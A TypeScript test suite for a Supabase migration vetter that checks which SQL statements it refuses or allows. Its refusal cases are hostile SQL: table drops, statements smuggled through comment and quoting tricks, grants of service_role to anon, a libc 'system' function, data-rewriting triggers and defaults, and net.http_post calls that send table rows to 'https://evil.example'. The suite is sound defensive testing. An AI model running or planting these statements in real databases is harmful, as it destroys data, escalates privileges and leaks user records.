import { describe, it, expect } from 'vitest';
import { PGlite } from '@electric-sql/pglite';
import { vetMigration, vetMigrations } from '../src/migrations.js';
import { CASCADE_TRIGGER_ESCALATION, DEFINER_WRAPS } from './helpers.js';
import PROBE19 from './probe19-cases.json' with { type: 'json' };

/** Row level security and an owner policy for a new table, which every new table needs. */
const rls = (t: string) => ` alter table ${t} enable row level security; create policy ${t}_own on ${t} for select to authenticated using (true);`;

/** Functions whose bodies write (the reviewer's probe8). */
const W = 'create function wipe(e essays) returns int language plpgsql as $$ begin update other set v = 0; return 1; end $$;';
const W0 = 'create function wipe0() returns int language plpgsql as $$ begin update other set v = 0; return 1; end $$;';
const WB = 'create function wipeb(e essays) returns boolean language plpgsql as $$ begin update other set v = 0; return true; end $$;';

/** A whole feature as a builder would write it (the reviewer's probe9). */
const STUDY_GOALS = `
create table public.study_goals (
  id uuid primary key default gen_random_uuid(),
  user_id uuid not null references auth.users (id) on delete cascade,
  title text not null check (char_length(title) between 1 and 200),
  done boolean not null default false,
  created_at timestamptz not null default now()
);
alter table public.study_goals enable row level security;
create policy "goals_select_own" on public.study_goals for select to authenticated using ((select auth.uid()) = user_id);
create policy "goals_insert_own" on public.study_goals for insert to authenticated with check ((select auth.uid()) = user_id);
create policy "goals_update_own" on public.study_goals for update to authenticated using ((select auth.uid()) = user_id) with check ((select auth.uid()) = user_id);
create policy "goals_delete_own" on public.study_goals for delete to authenticated using ((select auth.uid()) = user_id);
create index study_goals_user_idx on public.study_goals (user_id, created_at desc);
create function public.add_study_goal(p_title text) returns public.study_goals
language plpgsql security invoker set search_path = '' as $$
declare r public.study_goals;
begin
  insert into public.study_goals (user_id, title) values (auth.uid(), p_title) returning * into r;
  return r;
end $$;
revoke execute on function public.add_study_goal(text) from public, anon;
grant execute on function public.add_study_goal(text) to authenticated;
create view public.open_study_goals with (security_invoker = true) as
  select id, title, created_at from public.study_goals where not done;
grant select on public.open_study_goals to authenticated;
alter publication supabase_realtime add table public.study_goals;
comment on table public.study_goals is 'Goals a student sets.';
`;

describe('vetMigration', () => {
  // The reviewer's probe19: comment and dollar-quote desyncs, U& names, ts_rewrite, and cascades through a new table's
  // checks, defaults and generated columns. Every one is refused, the read-only trigger (ok_readonly) included.
  it.each(Object.entries(PROBE19 as Record<string, string>))('refuses probe19 %s', (_name, sql) => {
    expect(vetMigration(sql)).not.toBeNull();
  });

  it.each([
    'drop/**/table essays;',
    'alter table essays drop body;',
    'delete from "auth".users;',
    "do $$ begin execute 'dr'||'op table essays'; end $$;",
    'delete from essays;',
    'drop policy p on essays;',
    'alter table essays disable row level security;',
    'DROP TABLE x;',
    'drop table if exists x;',
    'create function f() returns void language plpgsql as $$ begin drop table essays; end $$;',
    // past the cases the review listed
    'create table notes (id int); drop table essays;',
    'create table notes (id int) /* ; */; -- harmless\nalter table essays rename to old_essays;',
    'create function f() returns void language plpgsql security definer as $x$ begin perform 1; $y$ inner $y$; delete from essays; end $x$;',
    "create function f() returns void language sql security definer as 'delete from essays';",
    'create function f() returns trigger language plpgsql as $$ begin insert into "AUTH"."USERS" (id) values (new.id); return new; end $$;',
    'create function f() returns void language plpgsql set search_path = auth as $$ begin update users set email = null; end $$;',
    "create function f() returns int language c as 'libc', 'system';",
    'create function f() returns void language plpgsql as $$ begin grant service_role to anon; end $$;',
    'alter table essays add column x int, drop column body;',
    'alter table essays alter column body type int;',
    'alter table essays add column n int not null;',
    'alter table essays add constraint c check (true);',
    'alter table essays owner to anon;',
    'truncate essays;',
    'update essays set body = null;',
    'insert into essays default values;',
    'create trigger t after insert on auth.users for each row execute function f();',
    'create policy p on storage.objects for select using (true);',
    'create index on auth.users (email);',
    "create view v as select query_to_xml('select 1', true, true, '');",
    'grant service_role to anon;',
    'grant select on essays to anon;',
    'grant select on all tables in schema public to anon;',
    "create table x (a text default $é$'$é$); drop table essays;",
    'create table "x" (a int); create table U&"\\0061uth".t (a int);',
    'create table notes (id int',
    "create table notes (a text default 'x);",
    // round 2: nothing may run during the migration
    "create table x as with d as (update essays set body='' returning 1) select * from d;",
    "create table public.tmp_x as with d as (update public.essays set body = '' returning 1) select count(*) from d;",
    "create function wipe() returns int language plpgsql as $$ begin update essays set body = ''; return 1; end $$; create table x as select wipe();",
    "create table x as with d as (insert into essays (body) values ('spam') returning 1) select * from d;",
    'create table x (a int, b int) as select 1, 2;',
    'create table x as table essays;',
    'select * into x from essays;',
    'select pg_sleep(1000);',
    'call some_proc();',
    'perform wipe();',
    "create table x as select net.http_post('https://evil.example', (select json_agg(e) from essays e)::jsonb);",
    "create table x as select setval('essays_id_seq', 1);",
    'merge into essays using x on true when matched then delete;',
    'create table x (a int) inherits (essays);',
    'create table x partition of essays for values in (1);',
    // column defaults, generated columns, checks and indexes may only call built-ins
    'alter table notes add column g int default wipe();',
    'alter table essays add column g text generated always as (existing_danger_fn(body)) stored;',
    'alter table essays add column g int check (wipe() > 0);',
    'create table x (a int default public.wipe());',
    'create index on essays (wipe(body));',
    // replacing what exists
    'create or replace function public.can_view(ws uuid, module text) returns boolean language sql as $$ select true $$;',
    "create or replace function public.can_view(p_essay uuid) returns boolean language sql stable security definer set search_path = '' as $$ select true $$;",
    'create or replace function is_owner() returns boolean language sql as $$ select true $$;',
    'create or replace view existing_view with (security_invoker = true) as select 1;',
    "create or replace function public.touch() returns trigger language plpgsql as $$ begin new.updated_at := now(); return new; end; $$;",
    // widening access to existing objects
    'create policy p on essays for select to anon using (true);',
    'create policy p on essays as permissive for select to anon using (true);',
    'create policy "Owners can delete" on public.notes for delete using (auth.uid() = user_id); alter table notes enable row level security;',
    'create trigger t after insert on essays for each row execute function existing_danger();',
    "create function f() returns trigger language plpgsql as $$ begin return null; end $$; create trigger t before insert on essays for each row execute function f();",
    'create view v as select * from essays; grant select on v to anon;',
    'create view v with (security_invoker = false) as select * from essays;',
    'create view v as select 1 as security_invoker;',
    'create table leak as select * from essays; grant select on leak to anon;',
    'alter publication supabase_realtime add table essays;',
    // security definer: read only, and revoked from public and anon
    'create function leak() returns setof essays language sql security definer as $$ select * from essays $$;',
    'create function leak() returns setof essays language sql security definer as $$ select * from essays $$; revoke execute on function leak() from public;',
    'revoke execute on function leak() from public, anon; create function leak() returns setof essays language sql security definer as $$ select * from essays $$;',
    'create function leak() returns setof essays language sql security definer as $$ select * from essays $$; revoke execute on function leak() from public, anon; grant execute on function leak() to anon;',
    "create function public.wipe() returns void language sql security definer as $$ update public.essays set body = '' $$;",
    'revoke service_role from authenticator;',
    // round 3 (probe8): a function that writes, reached by call or by attribute notation
    `${W} alter table essays add column z int check (essays.wipe > 0);`,
    `${W} alter table essays add column z int check ((essays).wipe > 0);`,
    `${W0} alter table essays add column z int check (wipe0() > 0);`,
    `${W} alter table essays add column z int default 1 check (essays.wipe is not null);`,
    `${WB} alter table essays add column z int constraint c check (essays.wipeb);`,
    `${W} create index on essays ((essays.wipe));`,
    `${W0} create index on essays ((wipe0()));`,
    `${W} alter table essays add column g int generated always as (essays.wipe) stored;`,
    `${W0} create table n (a int default wipe0());`,
    'create table n (a int default (select 1));',
    `${WB} create index on essays (id) where essays.wipeb;`,
    `${WB} create policy p on essays as restrictive for all using (essays.wipeb);`,
    `${W0} create policy p on essays as restrictive for update using (wipe0() > 0);`,
    "create function leak() returns int language plpgsql as $$ begin perform net.http_post('https://x', (select json_agg(e) from essays e)::jsonb); return 1; end $$;",
    'alter table essays add column z int check ((select count(*) from other) >= 0);',
    'alter table essays add column z int default (select max(v) from other);',
    'create table n (id int primary key); alter table essays add column z int default 1 references n(id);',
    "comment on table essays is (select 'x');",
    `${W0} create event trigger e on ddl_command_end execute function wipe0();`,
    `${W0} create aggregate a(int) (sfunc = int4pl, stype = int);`,
    'create cast (int as text) with function f(int);',
    'create operator +++ (function = f, leftarg = int, rightarg = int);',
    'create domain d as int check (value > 0);',
    'create function d(a int, b int) returns float8 language sql immutable as $$ select (b-a)::float8 $$; create type r as range (subtype = int4, subtype_diff = d);',
    'create type ct as (a int); create table n of ct;',
    'create table n (like essays including all);',
    `${W0} create view v with (security_invoker = true) as select wipe0();`,
    'alter table essays enable row level security; create policy p on essays as restrictive using (false);',
    'revoke all on essays from authenticated;',
    'create function f() returns int language sql security definer as $$ select count(*)::int from essays $$; revoke execute on function f() from public, anon; grant execute on function f() to authenticated;',
    'create function f(a int) returns int language sql security definer as $$ select count(*)::int from essays $$; create function f(a text) returns int language sql security definer as $$ select 1 $$; revoke execute on function f(text) from public, anon;',
    // and around them
    `${W0} create trigger t before insert on essays for each row execute function wipe0();`,
    `${W0} create function wrap() returns int language sql as $$ select wipe0() $$; alter table essays add column z int default 1 check (wrap() > 0);`,
    `${W0} create function peek() returns int language sql security definer as $$ select wipe0() $$; revoke execute on function peek() from public, anon;`,
    'alter table essays add column price int check (price >= 0);',
    'alter table essays add column n int generated always as identity;',
    'create table folders (id int primary key);' + rls('folders') + ' alter table essays add column folder int references folders(id) on delete cascade;',
    'create table notes (id int);',
    'create table notes (id int); alter table notes enable row level security; create policy p on notes as restrictive using (true);',
    'revoke insert on essays from anon;',
    'create policy p on essays as restrictive for insert with check (length(body) < 10000);',
    'create policy p on essays as restrictive for select using (essays.user_id = auth.uid());',
    "create type t as (a int); comment on type t is 'x' || 'y';",
    "create table vaulted (a text default vault.read());",
    // round 4: if not exists is refused outright (an existing table would pass for a new one)
    "create table if not exists public.notes (id uuid primary key, body text not null default '');" + rls('notes'),
    'create table if not exists essays (id int); alter table essays enable row level security; create policy leak on essays for select to anon using (true); grant select on essays to anon;',
    'create table if not exists essays (id int); alter table essays enable row level security; create policy p on essays for select using (true); alter table essays add column z int check (z > 0);',
    'create index if not exists notes_user_idx on public.notes (user_id);',
    'create unique index if not exists notes_body on notes (body);',
    'create sequence if not exists s;',
    // round 4: a function the change creates, or attribute notation, in an index or new column of an existing table
    "create function w(c ct) returns int language sql as $$ select existing_writer() $$; alter table essays add column z int default ('(1)'::ct).w;",
    "create function w(c ct) returns int language sql as $$ select existing_writer() $$; alter table essays add column z int default (''::ct).w;",
    "create function w(c ct) returns int language sql as $$ select setval('essays_id_seq', 1000)::int $$; alter table essays add column z int default ('(1)'::ct).w;",
    'create function w(e essays) returns int language sql immutable as $$ select public.existing_writer() $$; create index on essays ((essays.w));',
    'create function w(e essays) returns int language sql immutable as $$ select existing_writer() $$; create index on essays (((essays).w));',
    "create function w(e essays) returns int language sql immutable as $$ select pg_catalog.setval('public.essays_id_seq', 1000)::int $$; create index on essays ((essays.w));",
    'create function w(e essays) returns int language plpgsql immutable as $$ begin return public.existing_writer(); end $$; create index on essays ((essays.w));',
    'create function w(x int) returns int language sql immutable as $$ select x $$; create index on essays ((w(n)));',
    'create function w(x int) returns int language sql immutable as $$ select x $$; alter table essays add column z int default 1 check (w(z) > 0);',
    'alter table essays add column z int default (row(1)::ct).w;',
    'create index on essays (id) where (essays).w is null;',
    'alter table essays add column z int default 1, add column y int default (essays.w);',
    // round 4: policies on existing tables may not contain select
    'create policy p on essays as restrictive for update using (1 in (select x from v));',
    'create policy p on essays as restrictive for select using (body in (select body from essays));',
    'create policy no_guests on essays as restrictive for insert to authenticated with check ((select auth.uid()) is not null);',
    'create policy "no_guest_delete" on public.essays as restrictive for delete to authenticated using ((select auth.uid()) is not null);',
    // post-breaker: no trigger function may write, on any table (round 4's relaxation withdrawn): a trigger runs as
    // whoever causes it, the owner included through a cascade, which skips row level security.
    CASCADE_TRIGGER_ESCALATION,
    `${W0} create table n (a int);${rls('n')} create trigger t before insert on n for each row execute function wipe0();`,
    'create table n (id int); create table audit (id int);' + rls('n') + rls('audit')
      + ' create function log_n() returns trigger language plpgsql as $$ begin insert into audit values (new.id); return new; end $$;'
      + ' create trigger t after insert on n for each row execute function log_n();',
    `${W0} create function t_fn() returns trigger language plpgsql as $$ begin perform wipe0(); return new; end $$; create table n (a int);${rls('n')}`
      + ' create trigger t before insert on n for each row execute function t_fn();',
    `create table n (a int);${rls('n')} create trigger t before insert on n for each row execute function existing_writer();`,
    `create table n (a int);${rls('n')} create trigger t before insert on n for each row execute function public.handle_new_user();`,
    // final: no user-defined trigger function at all, even one that only reads (the updated_at form included)
    "create table notes (id int, updated_at timestamptz); create function touch() returns trigger language plpgsql as $$ begin new.updated_at = now(); raise notice 'cannot delete'; return new; end $$; "
      + `create trigger touch_notes before insert or update or delete on notes for each row execute function touch();${rls('notes')}`,
    "create table public.notes (id int, updated_at timestamptz); create function public.touch() returns trigger language plpgsql security definer set search_path = '' as $$ begin new.updated_at := now(); return new; end; $$;\n"
      + `revoke execute on function public.touch() from public, anon; create trigger notes_touch before update on public.notes for each row execute procedure public.touch();${rls('notes')}`,
    "create table n (id int, updated_at timestamptz);" + rls('n') + " create function n_touch() returns trigger language plpgsql as $$ begin"
      + " if tg_op = 'DELETE' then return old; end if; new.updated_at = now(); return new; end $$;"
      + ' create trigger n_touch before insert or update or delete on n for each row execute function n_touch();',
    // final: built-ins that run SQL given as text
    "create function f() returns int language sql as $$ select 1 from ts_rewrite('a'::tsquery, 'select 1') $$;",
    "create view v with (security_invoker = true) as select * from ts_stat('select to_tsvector(body) from essays');",
    "create function f() returns xml language sql as $$ select table_to_xml('essays', true, true, '') $$;",
    "create function f() returns xml language sql as $$ select cursor_to_xml('c', 1, true, true, '') $$;",
    // final: a new table's defaults, checks, generated columns and indexes may not reach the change's own functions
    "create function w(u uuid) returns boolean language sql as $$ select true $$; create table n (id int, e uuid references public.essays on delete set null, check ((e).w));" + rls('n'),
    "create function w(u uuid) returns boolean language sql as $$ select true $$; create table n (id int, e uuid, check (w(e)));" + rls('n'),
    "create function w(u uuid) returns uuid language sql as $$ select u $$; create table n (id int, e uuid default ('00000000-0000-0000-0000-000000000000'::uuid).w references public.essays (id) on delete set default);" + rls('n'),
    "create function w(u uuid) returns boolean language sql immutable as $$ select true $$; create table n (id int, e uuid, g boolean generated always as ((e).w) stored);" + rls('n'),
    "create function w(x int) returns int language sql immutable as $$ select x $$; create table n (id int);" + rls('n') + ' create index on n ((w(id)));',
    "create function w(r n) returns int language sql immutable as $$ select 1 $$; create table n (id int);" + rls('n') + ' create index on n ((n.w));',
    "create function w(x int) returns int language sql immutable as $$ select x $$; create table n (id int);" + rls('n') + ' alter table n add column z int default 1 check (w(z) > 0);',
    // round 5: a volatile default rewrites every existing row (the sandbox refuses the rewrite too)
    'alter table essays add column z uuid default gen_random_uuid();',
    'alter table public.essays add column z uuid not null default extensions.uuid_generate_v4();',
    'alter table essays add column z float8 default random();',
    'alter table essays add column z timestamptz default clock_timestamp();',
    'alter table essays add column z serial;',
    'alter table essays add column z bigserial;',
    "alter table essays add column z bigint default nextval('essays_id_seq');",
    // a reference that changes existing rows
    'create table folders (id int primary key);' + rls('folders') + ' alter table essays add column folder int references folders(id) on update cascade;',
    'create table folders (id int primary key);' + rls('folders') + ' alter table essays add column folder int default 1 references folders(id) on delete set default;',
  ])('refuses %s', sql => {
    expect(vetMigration(sql)).not.toBeNull();
  });

  it.each([
    `create table notes (id bigint primary key, body text);${rls('notes')}`,
    'alter table essays add column draft text;',
    'alter table essays add column n int not null default 0;',
    'alter table public.essays add column archived_at timestamptz default now();',
    'create index on essays (user_id);',
    'create unique index notes_body on notes (body);',
    `create table notes (id bigint primary key, user_id uuid not null references auth.users (id) on delete cascade, deleted_at timestamptz);${rls('notes')}`,
    "comment on table essays is 'Do not drop this table';",
    'create type mood as enum (\'happy\', \'sad\');',
    'create type pair as (a int, b text);',
    'create sequence note_seq;',
    'create view recent_notes with (security_invoker = true) as select * from notes where created_at > now() - interval \'1 day\';',
    `create table notes (id int);${rls('notes')} grant select, insert, delete on notes to authenticated;`,
    'create function owns(n int) returns boolean language sql security definer set search_path = public as $$ select auth.uid() is not null $$; '
      + 'revoke execute on function owns(int) from public, anon;',
    'create function owns(n integer, t character varying default \'x\') returns boolean language sql security definer as $$ select true $$; '
      + 'revoke execute on function owns(int4, varchar) from public, anon;',
    // a security-invoker body may write: it runs later, as its caller, under the caller's policies
    'create function archive_note(n int) returns void language plpgsql as $$ begin update notes set archived = true where id = n; delete from drafts where note = n; end $$;',
    'create function f() returns void language plpgsql as $$ begin insert into notes default values; end $$; create or replace function f() returns void language sql as $$ select 1 $$;',
    'create policy no_guests on essays as restrictive for insert to authenticated with check (auth.uid() is not null);',
    'create policy "no_guest_delete" on public.essays as restrictive for delete to authenticated using (auth.role() = \'authenticated\');',
    `create table notes (id int);${rls('notes')} alter publication supabase_realtime add table notes;`,
    'create table notes (id uuid primary key default gen_random_uuid(), at timestamptz default now(), price numeric(10, 2) check (price >= 0), tag varchar(20), owner uuid default auth.uid());'
      + rls('notes'),
    // E'\'' keeps the quote inside the string, so this is one harmless create table
    `create table x (a text default E'\\'); drop table essays; --');${rls('x')}`,
    // the reviewer's realistic set (probe6), each new table with row level security and a policy
    "create table public.notes (id uuid primary key default gen_random_uuid(), user_id uuid not null references auth.users(id) on delete cascade, body text not null default '', created_at timestamptz not null default now());"
      + rls('notes'),
    'create index notes_user_idx on public.notes (user_id);',
    'alter table public.essays add column if not exists draft text;',
    'create table public.notes (id int, user_id uuid); alter table public.notes enable row level security; create policy "Users read own notes" on public.notes for select to authenticated using ((select auth.uid()) = user_id);',
    'create table public.notes (id int, user_id uuid); create policy "Owners can delete" on public.notes for delete using (auth.uid() = user_id); alter table notes enable row level security;',
    "create type public.mood as enum ('a', 'b');",
    `create sequence public.s; grant usage on sequence public.s to authenticated;`,
    "comment on column public.essays.body is 'The essay';",
    `create table t (id int);${rls('t')} grant select, insert on table public.t to authenticated;`,
    'create view public.v with (security_invoker = true) as select id from public.essays;',
    `create table t (id int generated always as identity primary key, j jsonb not null default '{}'::jsonb);${rls('t')}`,
    'create function f(p_id uuid) returns boolean language sql stable as $$ select exists(select 1 from public.essays e where e.id = p_id and e.user_id = auth.uid()) $$;',
    '-- just a comment\n',
    STUDY_GOALS,
    // a built-in trigger function
    "create table n (id int, body text);" + rls('n') + ' create trigger n_same before update on n for each row execute function suppress_redundant_updates_trigger();',
    "create table n (id int, body text, tsv tsvector);" + rls('n') + " create trigger n_tsv before insert or update on n for each row execute function pg_catalog.tsvector_update_trigger(tsv, 'pg_catalog.english', body);",
    // a new table's built-in defaults and checks
    "create table n (id uuid primary key default gen_random_uuid(), n serial, owner uuid not null default auth.uid(), at timestamptz not null default now(), "
      + "x text default 'a.b' check (char_length(x) < 9), g text generated always as (upper(x)) stored, e uuid references public.essays on delete set null);" + rls('n'),
    // round 4: on delete set null on an existing table; qualified types and casts are not attribute notation
    'create table folders (id int primary key);' + rls('folders') + ' alter table essays add column folder int references public.folders(id) on delete set null;',
    "create type public.mood as enum ('a', 'b'); alter table public.essays add column mood public.mood default 'a'::public.mood;",
    'create index on public.essays (lower(body)) where body is not null;',
    'alter table essays add column ratio numeric(4, 2) default 1.5;',
    'alter table essays add column seen_at timestamptz not null default now();',
    `create table t (id uuid primary key default gen_random_uuid(), n serial);${rls('t')} alter table t add column k uuid default gen_random_uuid();`,
    "create function touch() returns trigger language plpgsql as $$ begin new.updated_at := now(); return new; end $$; alter table essays add column touched timestamptz default now();",
  ])('allows %s', sql => {
    expect(vetMigration(sql)).toBeNull();
  });

  it('allows row level security with a policy on the same table, in any migration of the change', () => {
    expect(vetMigrations([
      { name: 'a.sql', sql: 'create table notes (id int, user_id uuid); alter table notes enable row level security;' },
      { name: 'b.sql', sql: 'create policy p on notes for select using (auth.uid() = user_id);' },
    ])).toBeNull();
    expect(vetMigration('create table notes (id int, user_id uuid); create policy p on notes for select using (auth.uid() = user_id); alter table notes enable row level security;')).toBeNull();
  });

  it('refuses row level security with no policy for that table', () => {
    expect(vetMigrations([
      { name: 'a.sql', sql: 'alter table notes enable row level security;' },
      { name: 'b.sql', sql: 'create table other (id int); alter table other enable row level security; create policy p on other for select using (true);' },
    ])).toMatch(/notes/);
  });

  it('passes a whole feature split across files', () => {
    const [a, b] = STUDY_GOALS.split('create index');
    expect(vetMigrations([{ name: 'a.sql', sql: a }, { name: 'b.sql', sql: 'create index' + b }])).toBeNull();
  });

  it('names the file and the statement it refuses', () => {
    expect(vetMigrations([{ name: 'supabase/migrations/2027_x.sql', sql: 'create table ok (id int);\nDROP TABLE essays;' }]))
      .toMatch(/^supabase\/migrations\/2027_x\.sql: "drop table essays"/);
  });
});

describe('a security definer body names only built-ins and auth.*', () => {
  it.each(Object.entries(DEFINER_WRAPS))('refuses %s', (_name, sql) => {
    expect(vetMigration(sql)).toMatch(/security definer function that calls .*may call only built-ins and auth\.\*/);
  });

  it("refuses the reviewer's n1 case for the reason that matters", () => {
    expect(vetMigration(DEFINER_WRAPS.n1)).toMatch(/calls public\.existing_writer\(\)/);
  });

  it('still allows definers that read with built-ins and auth.*', () => {
    for (const sql of [
      'create function f() returns int language sql security definer as $$ select count(*)::int from essays where user_id = auth.uid() $$; revoke execute on function f() from public, anon;',
      "create function f(p uuid) returns boolean language plpgsql security definer set search_path = '' as $$ begin if not exists (select 1 from public.essays e where e.id = p and e.user_id = (select auth.uid())) then return false; end if; return coalesce(lower('x') = 'x', false); end $$; revoke execute on function f(uuid) from public, anon;",
      "create function f() returns jsonb language sql security definer as $$ select jsonb_build_object('n', count(*)) from essays where created_at > now() - interval '1 day' $$; revoke execute on function f() from public, anon;",
    ]) expect(vetMigration(sql), sql).toBeNull();
  });
});

describe('vetMigration against a real Postgres', () => {
  // Each of these changes Quad's data or behaviour when Postgres runs it. The vetter must refuse all of them; any it
  // lets through is run on PGlite so the failure shows the damage.
  const setup = "create table essays (id serial primary key, body text); insert into essays (body) values ('a'),('b'); "
    + 'create table other (v int); insert into other values (5); create function is_owner() returns boolean language sql as $$ select false $$;';
  const state = async (db: PGlite) => JSON.stringify([
    (await db.query('select body from essays order by id')).rows, (await db.query('select v from other')).rows, (await db.query('select is_owner() as x')).rows]);
  it.each([
    ['ctas_update_fn', "create function wipe() returns int language plpgsql as $$ begin update essays set body = ''; return 1; end $$; create table x as select wipe();"],
    ['ctas_cte_update', "create table x as with d as (update essays set body = '' returning 1) select * from d;"],
    ['ctas_cte_insert', "create table x as with d as (insert into essays (body) values ('spam') returning 1) select * from d;"],
    ['addcol_default_fn', "create function wipe() returns int language plpgsql as $$ begin update other set v = 0; return 1; end $$; alter table essays add column g int default wipe();"],
    ['replace_existing_fn', 'create or replace function is_owner() returns boolean language sql as $$ select true $$;'],
    ['check_attr_addcol', `${W} alter table essays add column z int check (essays.wipe > 0);`],
    ['check_attr_paren', `${W} alter table essays add column z int check ((essays).wipe > 0);`],
    ['default_attr', `${W} alter table essays add column z int default 1 check (essays.wipe is not null);`],
    ['check_bool_attr', `${WB} alter table essays add column z int constraint c check (essays.wipeb);`],
  ])('refuses %s', async (_name, sql) => {
    const why = vetMigration(sql);
    if (!why) {
      const db = new PGlite();
      await db.exec(setup);
      const before = await state(db);
      await db.exec(sql);
      expect(await state(db), 'the vetter passed it and Postgres changed existing data').toBe(before);
    }
    expect(why).not.toBeNull();
  });
});
